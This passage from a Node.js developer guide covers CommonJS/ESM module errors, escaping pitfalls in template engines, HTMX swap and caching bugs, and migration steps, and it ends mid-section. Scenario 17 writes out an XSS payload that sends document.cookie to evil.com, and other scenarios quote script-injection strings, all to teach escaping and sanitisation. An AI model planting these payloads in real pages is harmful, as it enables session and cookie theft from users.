### 6.6 Side-by-Side Comparison: Same Partial in EJS, Handlebars, Nunjucks & Server-Side JSX

To see how each HTML alternative handles the exact same `incident-row` component:

#### EJS (`incident-row.ejs`)
```html
<tr id="row-<%= inc.id %>">
  <td><%= inc.id %></td>
  <td><%= inc.title %></td>
  <td><%= inc.severity %></td>
  <td><%= inc.status %></td>
  <td>
    <% if (inc.status === 'OPEN') { %>
      <button type="button" hx-post="/incidents/<%= inc.id %>/resolve" hx-target="#row-<%= inc.id %>" hx-swap="outerHTML">
        Resolve
      </button>
    <% } else { %>
      <span class="muted">Done</span>
    <% } %>
  </td>
</tr>
```

#### Handlebars (`incident-row.hbs`)
```handlebars
<tr id="row-{{inc.id}}">
  <td>{{inc.id}}</td>
  <td>{{inc.title}}</td>
  <td>{{inc.severity}}</td>
  <td>{{inc.status}}</td>
  <td>
    {{#if (eq inc.status "OPEN")}}
      <button type="button" hx-post="/incidents/{{inc.id}}/resolve" hx-target="#row-{{inc.id}}" hx-swap="outerHTML">
        Resolve
      </button>
    {{else}}
      <span class="muted">Done</span>
    {{/if}}
  </td>
</tr>
```

#### Nunjucks (`incident-row.njk`)
```njk
<tr id="row-{{ inc.id }}">
  <td>{{ inc.id }}</td>
  <td>{{ inc.title }}</td>
  <td>{{ inc.severity }}</td>
  <td>{{ inc.status }}</td>
  <td>
    {% if inc.status == "OPEN" %}
      <button type="button" hx-post="/incidents/{{ inc.id }}/resolve" hx-target="#row-{{ inc.id }}" hx-swap="outerHTML">
        Resolve
      </button>
    {% else %}
      <span class="muted">Done</span>
    {% endif %}
  </td>
</tr>
```

#### Server-Side TSX (`IncidentRow.tsx` in Hono)
```tsx
import type { FC } from 'hono/jsx';

interface Incident {
  id: string;
  title: string;
  severity: string;
  status: 'OPEN' | 'RESOLVED';
}

export const IncidentRow: FC<{ inc: Incident }> = ({ inc }) => (
  <tr id={`row-${inc.id}`}>
    <td>{inc.id}</td>
    <td>{inc.title}</td>
    <td>{inc.severity}</td>
    <td>{inc.status}</td>
    <td>
      {inc.status === 'OPEN' ? (
        <button
          type="button"
          hx-post={`/incidents/${inc.id}/resolve`}
          hx-target={`#row-${inc.id}`}
          hx-swap="outerHTML"
        >
          Resolve
        </button>
      ) : (
        <span class="muted">Done</span>
      )}
    </td>
  </tr>
);
```

---

## 7. 38 Basic-to-Advanced Interview Scenarios (Modules, Templates & HTMX)

### Part A: JavaScript Module Systems — `.js`, `.mjs`, `.cjs`, ESM & CommonJS (Scenarios 1–16)

#### Scenario 1 (Basic — Modules): `SyntaxError: Cannot use import statement outside a module`
- **Symptom:** Running `node server.js` with `import express from 'express';` crashes immediately with `SyntaxError`.
- **Root Cause:** Without `"type": "module"` in the nearest `package.json`, Node.js treats `.js` files as **CommonJS** by default.
- **Fix:** Either add `"type": "module"` to `package.json`, or rename the file to `server.mjs`.

#### Scenario 2 (Basic — Modules): `ReferenceError: require is not defined in ES module scope`
- **Symptom:** Inside an `.mjs` file (or `.js` under `"type": "module"`), calling `require('./legacy.cjs')` or `require('./package.json')` throws `ReferenceError`.
- **Root Cause:** ESM files are not wrapped in Node's CJS `(exports, require, module, __filename, __dirname)` function wrapper, so `require` does not exist as a free variable.
- **Fix:** Use `import` (or dynamic `await import()`), or create a scoped `require` using `import { createRequire } from 'node:module'; const require = createRequire(import.meta.url);`.

#### Scenario 3 (Basic — Modules): `ReferenceError: __dirname is not defined in ES module scope`
- **Symptom:** `path.join(__dirname, 'views')` crashes in `.mjs`.
- **Root Cause:** `__dirname` and `__filename` are CommonJS wrapper parameters, not global variables in ESM.
- **Fix:**
  ```js
  import { dirname, join } from 'node:path';
  import { fileURLToPath } from 'node:url';
  const __dirname = dirname(fileURLToPath(import.meta.url));
  // Or in Node 20.11+: import.meta.dirname
  ```

#### Scenario 4 (Basic — Modules): `exports = myFunction` Returns Empty Object `{}` in CommonJS
- **Symptom:** `// math.cjs` writes `exports = (a, b) => a + b;`, and `const add = require('./math.cjs'); add(1, 2);` throws `TypeError: add is not a function`.
- **Root Cause:** `require()` returns `module.exports`, not the local `exports` parameter. Reassigning `exports = ...` only rebinds the local variable and breaks the alias to `module.exports`.
- **Fix:** Always write `module.exports = (a, b) => a + b;` when replacing the whole export, or attach properties (`exports.add = ...`).

#### Scenario 5 (Basic — Modules): Missing File Extension in ESM `import './utils'`
- **Symptom:** `import { formatDate } from './utils';` works in TypeScript/Webpack, but crashes in Node.js `.mjs` with `ERR_MODULE_NOT_FOUND`.
- **Root Cause:** Node.js ESM requires **explicit file extensions** (`./utils.mjs` or `./utils.js`) and does not perform implicit `/index.js` directory resolution—to avoid slow filesystem `stat()` calls.
- **Fix:** Always include explicit extensions (`import { formatDate } from './utils.mjs';`)—even in TypeScript when using `"moduleResolution": "nodenext"` (write `.js` in TS imports so the compiled output resolves).

#### Scenario 6 (Intermediate — Modules): Live Bindings in ESM vs. Value Copy in CJS
- **Symptom:** A counter module exports `let count = 0; export function inc() { count++; }`. In CommonJS, `const { count, inc } = require('./counter.cjs'); inc(); console.log(count);` prints `0`. In ESM, `import { count, inc } from './counter.mjs'; inc(); console.log(count);` prints `1`.
- **Root Cause:** CJS destructuring copies the primitive `0` at `require()` time. ESM `import` creates a **live, read-only binding** pointing to the exact same memory slot inside `counter.mjs`.
- **Fix:** In CJS, export a getter or access `counterModule.count` instead of destructuring primitives. In ESM, remember imported bindings are read-only (`count = 5` in the importer throws `TypeError: Assignment to constant variable`).

#### Scenario 7 (Intermediate — Modules): `ERR_REQUIRE_ESM` When Legacy CJS App Imports Modern ESM-Only Package
- **Symptom:** A CommonJS project (`"type": "commonjs"`) installs `chalk@5` or `node-fetch@3` (ESM-only) and runs `const chalk = require('chalk');`, throwing `Error [ERR_REQUIRE_ESM]: require() of ES Module not supported`.
- **Root Cause:** In Node 18/20 (prior to 20.19+), `require()` is synchronous and cannot load ESM modules (which can be async via top-level `await`).
- **Fix:** Either:
  1. Use dynamic `const { default: chalk } = await import('chalk');` inside an `async` function (works in CJS!), OR
  2. Upgrade the project to `"type": "module"`, OR
  3. Upgrade to Node 22.12+ where synchronous `require(esm)` is enabled by default for ESM graphs without top-level `await`.

#### Scenario 8 (Intermediate — Modules): `Named export 'X' not found` When Importing a CJS Package in `.mjs`
- **Symptom:** `import { verify } from 'jsonwebtoken';` throws `SyntaxError: Named export 'verify' not found. The requested module 'jsonwebtoken' is a CommonJS module`.
- **Root Cause:** Node's `cjs-module-lexer` statically scans CJS files to guess named exports. If the CJS package assigns `module.exports` dynamically (e.g. via a loop or `Object.assign`), static analysis cannot detect named exports.
- **Fix:** Import the default export and destructure it:
  ```js
  import jwt from 'jsonwebtoken';
  const { verify } = jwt;
  ```

#### Scenario 9 (Intermediate — Modules): CommonJS Circular Dependency Returning Incomplete Object
- **Symptom:** `a.cjs` exports `exports.a = 1; const b = require('./b.cjs'); exports.a2 = 2;`. Meanwhile `b.cjs` runs `const a = require('./a.cjs'); console.log(a.a, a.a2);` and prints `1, undefined`.
- **Root Cause:** When `a.cjs` calls `require('./b.cjs')`, `a.cjs` is paused mid-execution. To prevent an infinite loop, Node returns the **partially populated `a.exports` object** as it exists at that moment (`{ a: 1 }`).
- **Fix:** Refactor shared logic into a third acyclic module `c.cjs`, or defer reading `a.a2` until inside a function called after both modules finish loading.

#### Scenario 10 (Intermediate — Modules): ESM Circular Dependency Temporal Dead Zone (`ReferenceError: Cannot access 'X' before initialization`)
- **Symptom:** `a.mjs` imports `b.mjs` and exports `export const A_VAL = 10;`. `b.mjs` imports `A_VAL` from `a.mjs` and reads `console.log(A_VAL)` at the top level.
- **Root Cause:** In ESM Phase 3 (Evaluation), `b.mjs` (the deeper dependency) executes *before* `a.mjs`. `A_VAL` has a linked memory slot from Phase 2, but it is still in the **Temporal Dead Zone (TDZ)** until `a.mjs` runs `const A_VAL = 10`.
- **Fix:** Never read circularly imported `const`/`let` values at module top-level—read them inside exported functions, or break the cycle.

#### Scenario 11 (Intermediate — Modules): Top-Level `await` Blocking Application Startup
- **Symptom:** Adding `await fetchRemoteConfig()` at the top level of `config.mjs` silently delays every module that imports `config.mjs`, or causes deadlocks in circular graphs.
- **Root Cause:** Top-level `await` turns `config.mjs` into an async module; the ESM loader pauses evaluation of all parent modules until that Promise settles.
- **Fix:** Only use top-level `await` for genuine startup prerequisites (DB pool, secret loading) with explicit timeouts (`AbortSignal.timeout(5000)`), never for unbounded network calls without fallback.

#### Scenario 12 (Intermediate — Modules): Tree-Shaking Failing Because of `export default { ... }` or Side Effects
- **Symptom:** Bundling a utility library with Vite/Rollup includes all 40 functions even though the app only imports `formatCurrency`.
- **Root Cause:** Exporting a single monolithic object `export default { formatCurrency, heavyPdfGen, ... }` prevents bundlers from statically dropping unused properties. Additionally, missing `"sideEffects": false` in `package.json` forces bundlers to keep files that might mutate globals on import.
- **Fix:** Use **named exports** (`export function formatCurrency() {}`) and declare `"sideEffects": false` (or `"sideEffects": ["*.css"]`) in `package.json`.

#### Scenario 13 (Advanced — Modules): `ERR_PACKAGE_PATH_NOT_EXPORTED` When Importing Internal File
- **Symptom:** Upgrading a library to v3 breaks `import helper from 'some-lib/dist/utils/helper.js'` with `ERR_PACKAGE_PATH_NOT_EXPORTED`.
- **Root Cause:** The library added an `"exports"` map in `package.json`, which **strictly encapsulates** the package—any subpath not explicitly listed in `"exports"` is forbidden by Node.js.
- **Fix:** Use the public API exported by `"."` or a documented subpath export; never depend on undocumented internal paths.

#### Scenario 14 (Advanced — Modules): The Dual-Package Hazard (`instanceof` Failing Across CJS & ESM)
- **Symptom:** A library ships both `dist/esm/error.mjs` and `dist/cjs/error.cjs`. A plugin throws `new CustomError()`, and the host app's `err instanceof CustomError` evaluates to `false`!
- **Root Cause:** One dependency loaded the ESM copy and another loaded the CJS copy—creating **two distinct `CustomError` class constructors** in memory.
- **Fix:** In library code, avoid `instanceof` across module boundaries (use a `Symbol.for('pkg.CustomError')` marker property or `code` discriminant), and keep stateful singletons in a single CJS/global core.

#### Scenario 15 (Advanced — Modules): TypeScript `"moduleResolution": "nodenext"` & `.js` Extension Confusion
- **Symptom:** In a TypeScript ESM project, writing `import { User } from './user.ts'` fails `tsc`, and `import { User } from './user'` fails `tsc` with `TS2835: Relative import paths need explicit file extensions`.
- **Root Cause:** TypeScript's `"nodenext"` resolver expects you to write the **output** extension (`./user.js`) in `.ts` source files, because `tsc` does not rewrite import specifiers when emitting `.js` files.
- **Fix:** Write `import { User } from './user.js';` in TypeScript (or enable `"allowImportingTsExtensions": true` + `"noEmit": true` when using Vite/tsx/Node `--experimental-strip-types`).

#### Scenario 16 (Advanced — Modules): `import.meta.resolve()` vs. `require.resolve()`
- **Symptom:** A plugin loader in `.mjs` needs to locate a sibling asset or peer dependency path without importing it, but `require.resolve()` is unavailable.
- **Root Cause:** `require.resolve` is CJS-only.
- **Fix:** Use standard ESM `import.meta.resolve('./worker.mjs')` (synchronous in Node 20.6+, returns a `file://` URL string, convert with `fileURLToPath()`).

---

### Part B: Pug, EJS, Handlebars & Nunjucks Scenarios (Scenarios 17–26)

#### Scenario 17 (Basic — Pug): Stored XSS via `!{}` or `!=` Interpolation
- **Symptom:** A user sets their profile bio to `<img src=x onerror=fetch('https://evil.com?c='+document.cookie)>`, and Pug renders it as executable HTML because the template used `p!= user.bio` or `div !{user.bio}`.
- **Root Cause:** `!=` and `!{}` disable Pug's built-in HTML escaping.
- **Fix:** Always use `=` (`p= user.bio`) or `#{user.bio}` for untrusted text. If rich HTML is required, sanitize on write or render via `sanitize-html` / `DOMPurify` before passing to `!{}`.

#### Scenario 18 (Basic — Pug): Mixed Tabs and Spaces `SyntaxError: Inconsistent indentation`
- **Symptom:** A `.pug` file fails to compile with `Inconsistent indentation. Expecting either 2 or 4 spaces/tabs`.
- **Root Cause:** Pug uses whitespace to build the HTML AST. Mixing 2-space indentation with a tab character breaks the lexer.
- **Fix:** Configure `.editorconfig` (`indent_style = space`, `indent_size = 2`) for `*.pug` and add `pug-lint` in CI.

#### Scenario 19 (Basic — Pug): Passing Dynamic `class` Arrays and Boolean Attributes
- **Symptom:** Writing `button(class="btn" disabled=isBusy)` renders `disabled="false"` when `isBusy` is `false`, which still disables the HTML button! (Or wait: in Pug, `disabled=false` omits the attribute, whereas `disabled="false"` sets the string `"false"`!)
- **Root Cause:** In HTML, *any* presence of `disabled` (even `disabled="false"`) disables the button. In Pug, passing a JavaScript boolean `disabled=isBusy` omits `disabled` when `isBusy === false`, whereas interpolating a string `disabled=`${isBusy}`` outputs `disabled="false"`.
- **Fix:** Always pass raw booleans to boolean attributes (`button(disabled=isBusy)`) and arrays/objects to `class` (`div(class=['card', isUrgent && 'card--urgent'])`).

#### Scenario 20 (Intermediate — Pug): `block` Overwriting vs. `append` / `prepend` in Layout Inheritance
- **Symptom:** A child template defines `block headScripts` to add a chart script, accidentally wiping out the base layout's global `<script>` tag inside `block headScripts`.
- **Root Cause:** By default, `block name` in a child template **replaces** the parent block's content completely.
- **Fix:** Use `block append headScripts` (or `block prepend headScripts`) in the child template so parent scripts are preserved.

#### Scenario 21 (Intermediate — Pug): Embedding JSON Safely in `<script>` Tags Without `</script>` Injection
- **Symptom:** Passing server data to client JS via `script. const DATA = !{JSON.stringify(payload)};` breaks or executes XSS if `payload.name` contains `"</script><script>alert(1)</script>"`!
- **Root Cause:** `JSON.stringify` does **not** escape `/` or `<`, so `</script>` inside a JSON string prematurely closes the HTML `<script>` tag!
- **Fix:** Either serialize with `serialize-javascript` (`isJSON: true`), escape `<` as `\u003c` (`JSON.stringify(payload).replace(/</g, '\\u003c')`), or pass data in a `<script type="application/json" id="init-data">` tag or `data-*` attribute.

#### Scenario 22 (Basic — EJS): `<%=` vs. `<%-` XSS & Unescaped Include Trap
- **Symptom:** A developer writes `<%- user.email %>` thinking `<%-` trims whitespace, introducing an XSS hole; or writes `<%= include('partials/nav') %>`, rendering literal `&lt;nav&gt;` text on screen!
- **Root Cause:**
  - `<%=` **HTML-escapes** output (use for user data).
  - `<%-` outputs **raw unescaped HTML** (use *only* for `include()` partials or pre-sanitized HTML).
  - `<%-` vs `<%_` (whitespace slurping) are completely different tags.

#### Scenario 23 (Intermediate — EJS): Passing Express `res.locals` vs. Explicit Render Context & `Strict` Mode
- **Symptom:** An EJS partial fails with `ReferenceError: user is not defined` on routes that forgot to pass `{ user }` to `res.render()`.
- **Root Cause:** EJS compiles templates with a `with (locals)` block by default, throwing `ReferenceError` if a variable isn't in `locals` or `res.locals`.
- **Fix:** Populate shared layout data (current user, CSRF token, flash messages) via Express middleware on `res.locals`, and guard optional variables with `locals.user?.name`.

#### Scenario 24 (Intermediate — Handlebars): Prototype Pollution / Property Access Restriction (`allowProtoPropertiesByDefault`)
- **Symptom:** After upgrading Handlebars (4.6+), rendering a Mongoose document (`Model` instance) in `{{#each docs}} {{this.title}} {{/each}}` renders empty strings!
- **Root Cause:** To block Remote Code Execution (RCE) via prototype pollution, Handlebars disabled accessing inherited prototype properties (like Mongoose getters on `Document.prototype`) by default.
- **Fix:** Convert ORM/Mongoose documents to plain objects (`.lean()` in Mongoose, or `.toJSON()` / DTO mapping) before passing them to Handlebars—never pass raw ORM model instances directly to templates!

#### Scenario 25 (Intermediate — Handlebars): Registering Safe Block Helpers vs. Raw String Helpers
- **Symptom:** A custom Handlebars helper `Handlebars.registerHelper('link', (text, url) => `<a href="${url}">${text}</a>`)` either renders escaped `&lt;a&gt;` or becomes an XSS vector if invoked with `{{{link ...}}}`.
- **Root Cause:** Returning a plain string from a helper is escaped by `{{...}}`. Returning `new Handlebars.SafeString(...)` bypasses escaping *for the entire returned string*—including `text` and `url`!
- **Fix:** Escape untrusted inputs *inside* the helper first using `Handlebars.escapeExpression(text)`, validate URL protocol, and *then* wrap in `new Handlebars.SafeString(...)`.

#### Scenario 26 (Advanced — Nunjucks): Memory Leak / Slow SSR from `noCache: true` in Production
- **Symptom:** An Express + Nunjucks server hits 100% CPU at only 50 requests/second.
- **Root Cause:** `nunjucks.configure('views', { autoescape: true, noCache: true })` was left enabled in production, forcing Nunjucks to re-read from disk and re-compile templates on *every single HTTP request*.
- **Fix:** Set `noCache: process.env.NODE_ENV !== 'production'` (and in Pug/EJS, ensure `app.enable('view cache')` in production).

---

### Part C: HTMX & JSX/TSX Scenarios (Scenarios 27–38)

#### Scenario 27 (Basic — HTMX): `hx-swap="innerHTML"` vs. `hx-swap="outerHTML"` Duplicating Containers
- **Symptom:** Clicking "Resolve" on `<tr id="row-101">` nests a *second* `<tr id="row-101">` inside the first `<tr>`, breaking table layout.
- **Root Cause:** HTMX's default swap strategy is `innerHTML` (replaces the *inside* of `#row-101`). When the server returns a full `<tr id="row-101">...</tr>`, `innerHTML` puts `<tr>` inside `<tr>`!
- **Fix:** Use `hx-swap="outerHTML"` when the server returns the target element's own wrapper tag (`<tr>...</tr>`), or `innerHTML` when the server returns only the inner `<td>...</td>` cells.

#### Scenario 28 (Basic — HTMX): Clicking a Button Inside a `<form>` Triggers Full Page Reload Alongside HTMX
- **Symptom:** A `<button hx-post="/triage">` inside a `<form>` sends both the HTMX `POST` and a normal browser form `GET`/`POST` reload.
- **Root Cause:** `<button>` without `type` inside a `<form>` defaults to `type="submit"`.
- **Fix:** Always set `type="button"` on non-submit HTMX buttons, or put `hx-post` on the `<form>` itself (`<form hx-post="/triage">`).

#### Scenario 29 (Intermediate — HTMX): Browser Back Button Shows Raw Partial Fragment Instead of Full Page!
- **Symptom:** User searches with `hx-get="/incidents"` + `hx-push-url="true"`, navigates away, and hits the Browser Back button—seeing a naked `<tr>` fragment without CSS or `<header>`!
- **Root Cause:** The browser cached the `HX-Request: true` partial response under the same URL `/incidents?q=redis` as a normal browser navigation!
- **Fix:** Always set the HTTP **`Vary: HX-Request`** response header on routes that return different HTML for HTMX vs. full-page loads! That tells the browser cache and CDNs to key cached responses by both URL *and* `HX-Request`.

#### Scenario 30 (Intermediate — HTMX): `hx-swap-oob="true"` Not Updating Target Element
- **Symptom:** Server returns `<span id="open-badge" hx-swap-oob="true">Open: 2</span>` alongside the main row HTML, but `#open-badge` never updates.
- **Root Cause:** `hx-swap-oob` matches by **`id`** (`#open-badge`) and requires the element to be a **top-level sibling** in the response HTML (not nested inside the swapped `<tr>`), and the `#open-badge` element must already exist in the DOM.
- **Fix:** Place OOB elements at the top level of the partial response and verify matching `id`s.

#### Scenario 31 (Intermediate — HTMX): Handling 4xx / 5xx Validation Errors (HTMX Ignores 422 by Default!)
- **Symptom:** Server returns HTTP `422 Unprocessable Entity` with a Pug validation error form fragment, and HTMX **does nothing**—the error message never appears on screen!
- **Root Cause:** By design, HTMX **only swaps 2xx responses** (and 3xx redirects) by default, ignoring 4xx/5xx responses so server error pages don't overwrite UI widgets.
- **Fix:** Either:
  1. Configure `htmx:beforeSwap` globally for `422` (`if (evt.detail.xhr.status === 422) { evt.detail.shouldSwap = true; evt.detail.isError = false; }`), OR
  2. Use the `response-targets` HTMX extension (`hx-target-422="#form-errors"`).

#### Scenario 32 (Intermediate — HTMX): Re-Initializing Third-Party JS Widgets After HTMX Swaps (`htmx:afterSwap`)
- **Symptom:** A date-picker or Chart.js widget works on initial page load, but stops working inside rows loaded dynamically via `hx-get`.
- **Root Cause:** `DOMContentLoaded` only ran once at initial page load; newly swapped DOM nodes were never initialized.
- **Fix:** Initialize widgets inside `htmx.onLoad((el) => { initDatePickers(el); })` (which runs on initial load *and* on every HTMX swap!).

#### Scenario 33 (Advanced — HTMX): Infinite Loop with `hx-trigger="load"` or `every 5s`
- **Symptom:** A status widget `<div hx-get="/status" hx-trigger="load" hx-swap="outerHTML">` hammers the server in an infinite request loop!
- **Root Cause:** The server returned `<div hx-get="/status" hx-trigger="load" hx-swap="outerHTML">...</div>`. Because `outerHTML` replaced the `<div>` with another `<div>` that *also* has `hx-trigger="load"`, HTMX immediately fired `load` again!
- **Fix:** Use `hx-swap="innerHTML"` so the `hx-trigger="load"` container stays on the outer `<div>` and isn't re-mounted, or omit `hx-trigger="load"` from the server's returned fragment.

#### Scenario 34 (Advanced — HTMX): `HX-Redirect` vs. HTTP `302` on Session Timeout
- **Symptom:** Session expires, middleware returns `302 Redirect -> /login`, and HTMX swaps the entire `/login` HTML page *inside* `#row-101` in the table!
- **Root Cause:** `XMLHttpRequest` transparently follows `302` redirects and hands the `/login` HTML to HTMX's `200` swap handler!
- **Fix:** When `req.get('HX-Request') === 'true'` and auth fails, return HTTP `200` (or `401`) with the **`HX-Redirect: /login`** response header—HTMX will perform a full browser navigation to `/login`.

#### Scenario 35 (Basic — JSX/TSX): Expressions `{}` vs. Statements (`if` / `for`) Inside JSX
- **Symptom:** Writing `<div>{if (isOpen) { return 'Open'; }}</div>` inside `.tsx` fails to compile.
- **Root Cause:** JSX `{...}` interpolations compile to **function arguments** (`_jsx('div', { children: ... })`). JavaScript statements (`if`, `for`, `switch`) cannot be passed as function arguments—only **expressions** (ternaries `a ? b : c`, logical `&&`, `.map()`).
- **Fix:** Use ternaries, `.map()`, or compute values in variables before `return (...)`.

#### Scenario 36 (Intermediate — JSX/TSX): `0 && <Badge />` Rendering Literal `"0"` in React/JSX
- **Symptom:** Writing `{items.length && <ItemList items={items} />}` renders a stray `"0"` on screen when `items` is empty!
- **Root Cause:** In JS, `0 && <ItemList />` short-circuits and evaluates to `0` (falsy, *not* `false`/`null`/`undefined`). React/JSX renders numbers (`0`) as text nodes!
- **Fix:** Always use an explicit boolean comparison (`{items.length > 0 && <ItemList ... />}`) or ternary (`{items.length ? <ItemList ... /> : null}`).

#### Scenario 37 (Intermediate — JSX/TSX): Missing `key` or `dangerouslySetInnerHTML` XSS Trap
- **Symptom:** Passing user-authored markdown HTML into `<div dangerouslySetInnerHTML={{ __html: comment.html }} />` executes `<script>` / `onerror` XSS.
- **Root Cause:** `dangerouslySetInnerHTML` bypasses JSX's automatic string escaping.
- **Fix:** Sanitize with `DOMPurify.sanitize(comment.html)` before passing to `dangerouslySetInnerHTML`, or render structured AST/Markdown components directly in JSX.

#### Scenario 38 (Advanced — JSX/TSX): Server-Side JSX Streaming & Escaping vs. Pug/Nunjucks
- **Question:** When building a Node.js server-rendered portal with HTMX, why might a team choose **Hono Server-Side JSX** over **Pug/EJS/Handlebars**?
- **Answer:**
  - **Pug/EJS/Handlebars** rely on runtime string-based templates where typos in variable names (`inc.titl`) or missing props only fail at runtime (unless you add custom test coverage for every template).
  - **Server-Side TSX (Hono JSX / KitaJS HTML)** gives **full TypeScript compile-time type checking** for every prop, partial, and HTMX attribute, zero runtime template parsing overhead, and native `.mjs` ESM imports—at the cost of requiring a TypeScript build/strip step.

---

## 8. 6 Production War Room RCAs

### War Room RCA #1: Dual-Package Hazard Breaking Singleton DB Pool in Production
- **Severity:** SEV-1 (Exhausted PostgreSQL `max_connections` within 10 minutes of deploy)
- **Symptom:** An internal `@acme/db-pool` package was upgraded to ship dual CJS/ESM builds (`dist/cjs/index.cjs` and `dist/esm/index.mjs`). The main ESM Express app (`server.mjs`) imported `@acme/db-pool`, while a legacy CJS worker plugin (`worker.cjs`) `require('@acme/db-pool')`d it. Production opened **two separate connection pools** and `pool instanceof Pool` failed in healthchecks.
- **Root Cause:** Node.js maintains separate module caches for CJS (`require.cache`) and ESM (the ESM Module Map). Loading both `index.cjs` and `index.mjs` executed the module initialization code twice!
- **Fix:**
  1. Store the singleton pool reference on `globalThis[Symbol.for('acme.db.pool')]` so both CJS and ESM entrypoints share one pool instance.
  2. Better yet, ship a tiny CJS core state module and have the ESM wrapper re-export from it.

### War Room RCA #2: HTMX `hx-push-url` + Missing `Vary: HX-Request` Poisoning CDN Cache
- **Severity:** SEV-1 (Users hitting `/incidents` saw naked unstyled `<tr>` HTML fragments!)
- **Symptom:** After enabling Cloudflare/Nginx caching on `GET /incidents`, normal browser visitors occasionally received an HTML fragment (`<tr>...</tr>`) instead of the full page (`<!DOCTYPE html>...`).
- **Root Cause:** User A used HTMX search (`HX-Request: true`), and the CDN cached the partial `<tr>` response under the URL key `/incidents`. User B then navigated to `/incidents` in a browser (without `HX-Request`), and the CDN served User A's cached partial!
- **Fix:** Always emit `res.setHeader('Vary', 'HX-Request')` on every endpoint that branches on `req.get('HX-Request')`, and disable shared CDN caching (`Cache-Control: private, no-store`) on authenticated portal fragments.

### War Room RCA #3: Pug `!{}` Unescaped Interpolation Stored XSS
- **Severity:** SEV-1 (Security audit caught arbitrary JS execution in Incident Notes)
- **Symptom:** A support engineer pasted `<svg onload=alert(1)>` into an incident note, and viewing `/incidents/INC-101` executed the script.
- **Root Cause:** A developer used `.note-body!= note.markdownHtml` thinking `note.markdownHtml` was already safe, but the Markdown-to-HTML converter didn't strip raw HTML tags!
- **Fix:** Pass all rendered Markdown HTML through `sanitize-html` (with an explicit tag/attribute allowlist) *before* passing to Pug's `!=` / `!{}`, and add a Semgrep / ESLint rule banning raw `!=` / `!{}` without a `sanitize*` call.

### War Room RCA #4: ESM Top-Level `await` Deadlock at Server Boot
- **Severity:** SEV-2 (Process hung silently on startup with exit code 0!)
- **Symptom:** Adding `export const config = await loadVaultSecrets();` at the top level of `config.mjs` caused `node src/server.mjs` to hang or exit without listening on port 3000.
- **Root Cause:** `config.mjs` imported `logger.mjs`, which imported `config.mjs` to read `config.logLevel`. Because `config.mjs` had a top-level `await`, it created a **circular async module dependency**—each module waited for the other's Promise to settle, deadlocking Node's ESM evaluator (`Node exits with code 13 / unsettled TLA`)!
- **Fix:** Never use top-level `await` in a module that participates in a dependency cycle. Use an explicit `export async function initConfig()` called once in `server.mjs` entrypoint.

### War Room RCA #5: Handlebars `noEscape` + Mongoose Model Rendering Crash
- **Severity:** SEV-2 (`500 Internal Server Error` / blank fields on `/incidents`)
- **Symptom:** Migrating Mongoose 5 -> 7 with Handlebars 4.7 caused all `{{inc.title}}` fields to render blank!
- **Root Cause:** Handlebars 4.6+ blocks prototype property access by default to prevent RCE via prototype pollution, and Mongoose documents expose fields as getters on `Document.prototype`.
- **Fix:** Always call `.lean()` on Mongoose read queries (`Incident.find().lean()`) so plain JS objects are passed to Handlebars.

### War Room RCA #6: `require.cache` Mutation / Memory Leak in Dynamic Plugin Loader
- **Severity:** SEV-3 (Node heap OOM after 12 hours in dev/plugin runner)
- **Symptom:** A hot-reloading rule engine deleted `delete require.cache[file]` and re-`require()`d user rule scripts on every edit, eventually crashing with `JavaScript heap out of memory`.
- **Root Cause:** Deleting from `require.cache` does *not* unload native `.node` addons or clear `setInterval` / event listeners registered by the old module, and closures held elsewhere keep old V8 contexts alive.
- **Fix:** Run untrusted/hot-reloaded plugins in isolated `worker_threads` (or `vm` contexts) that can be cleanly terminated (`worker.terminate()`), or use versioned ESM dynamic imports (`import('./plugin.mjs?v=' + version)`) sparingly only in dev.

---

## 9. Deep-Dive Internals & Migration Playbooks

### 9.1 Step-by-Step Migration: CommonJS (`.js`) -> Native ESM (`"type": "module"`)

Migrating an existing Node.js/Express codebase from CommonJS to ESM cleanly requires a deterministic 6-step sequence:

1. **Audit dependencies:** Ensure all critical packages support ESM import (in Node 20+, ESM can `import` almost all CJS packages via default import).
2. **Add `"type": "module"`** to `package.json` (and set `"engines": { "node": ">=20.11.0" }` so `import.meta.dirname` is available).
3. **Rename any remaining CJS-only config files** (`jest.config.js`, `.eslintrc.js`, `postcss.config.js`) to **`.cjs`** (or migrate ESLint to flat config `eslint.config.mjs`).
4. **Convert syntax mechanically:**
   - `const x = require('./x');` -> `import x from './x.js';` (include explicit `.js`/`.mjs` extension!)
   - `module.exports = ...;` -> `export default ...;` or named `export`s.
   - `__dirname` / `__filename` -> `import.meta.dirname` / `import.meta.filename` (or `fileURLToPath(import.meta.url)`).
   - `require('./data.json')` -> `import data from './data.json' with { type: 'json' };` (or `createRequire`).
5. **Update TypeScript `tsconfig.json`:**
   ```json
   {
     "compilerOptions": {
       "module": "NodeNext",
       "moduleResolution": "NodeNext",
       "target": "ES2022",
       "strict": true
     }
   }
   ```
6. **Verify tests:** Migrate Jest CJS tests to **Vitest** or Node's built-in **`node --test`**, which both support native ESM without `--experimental-vm-modules` hacks.

---

### 9.2 Publishing a Dual CJS + ESM npm Library (Bulletproof `package.json`)

If you maintain a shared company SDK on npm/Artifactory that must work for both legacy CommonJS services and modern ESM/Vite apps:

```json
{
  "name": "@acme/ui-helpers",
  "version": "1.2.0",
  "type": "module",
  "main": "./dist/index.cjs",
  "module": "./dist/index.mjs",
  "types": "./dist/index.d.ts",
  "sideEffects": false,
  "exports": {
    ".": {
      "import": {
        "types": "./dist/index.d.mts",
        "default": "./dist/index.mjs"
      },
      "require": {
        "types": "./dist/index.d.cts",
        "default": "./dist/index.cjs"
      }
    }
  },
  "files": ["dist"]
}
```
- Build with **`tsup`** (`tsup src/index.ts --format esm,cjs --dts`) which generates `.mjs`, `.cjs`, `.d.mts`, and `.d.cts` in one command.
- Validate in CI with **`publint`** and **`@arethetypeswrong/cli` (`attw --pack`)** to catch broken `"exports"` or mismatched TypeScript `.d.ts` files before publishing!

---

### 9.3 HTMX Advanced Production Patterns

#### 1. Active Search with Request Deduplication (`hx-sync`) & Loading Indicator (`hx-indicator`)
```pug
div
  input(
    type="search"
    name="q"
    hx-get="/incidents"
    hx-trigger="input changed delay:300ms, search"
    hx-target="#incident-tbody"
    hx-sync="this:replace"
    hx-indicator="#search-spinner"
  )
  span#search-spinner.htmx-indicator Searching...
```
- **`hx-sync="this:replace"`** automatically aborts any previous in-flight `XMLHttpRequest` on that input when a new keystroke fires—eliminating race conditions without writing a single line of `AbortController` JS!
- **`.htmx-indicator`** has `opacity: 0` by default and automatically receives `.htmx-request` (`opacity: 1`) while the request is in flight.

#### 2. Infinite Scroll (`hx-trigger="revealed"`)
```pug
//- Last row of current page triggers loading the next page when scrolled into view!
if nextPage
